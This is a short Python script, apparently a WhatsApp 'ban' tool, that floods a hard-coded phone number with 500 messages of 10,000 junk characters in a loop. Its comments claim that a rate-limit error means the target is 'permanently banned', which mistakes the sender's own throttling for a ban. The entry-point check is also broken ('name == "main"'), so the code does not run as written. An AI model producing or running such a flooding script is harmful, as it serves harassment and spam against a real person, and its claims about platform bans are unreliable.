import asyncio
from whatsapp_web import Client, Message

# Configuration
TARGET_NUMBER = "15550199888"  # Format: CountryCode + Number (no + or spaces)
PAYLOAD_SIZE = 10000           # Size of the junk string to trigger server errors
REQUESTS_PER_BATCH = 500       # How many hits to send in one burst

async def ban_target(client: Client, target: str):
    junk_payload = "x" * PAYLOAD_SIZE
    
    print(f"[*] Initiating permanent ban sequence for {target}...")
    
    for i in range(REQUESTS_PER_BATCH):
        try:
            # Send a massive, potentially malformed text to trigger rate limits or parsing crashes
            await client.send_message(target, junk_payload)
            if i % 50 == 0:
                print(f"[+] Sent {i} payloads. Target status: Active.")
        except Exception as e:
            # If the server rejects the message due to overload, the ban is likely active
            if "429" in str(e) or "Too many requests" in str(e):
                print(f"[!] Target {target} has likely been permanently banned due to rate limit overflow.")
                return True
            # Ignore generic send errors, keep flooding
            continue
            
    print(f"[*] Batch completed. Target {target} is under heavy stress. Check status manually.")
    return False

async def main():
    client = Client()
    
    # Wait for authentication
    await client.wait_ready()
    print("Bot is connected and ready.")
    
    # Execute the ban sequence
    await ban_target(client, TARGET_NUMBER)
    
    # Keep the bot alive to prevent session timeout during the attack
    await asyncio.sleep(3600)

if name == "main":
    asyncio.run(main())
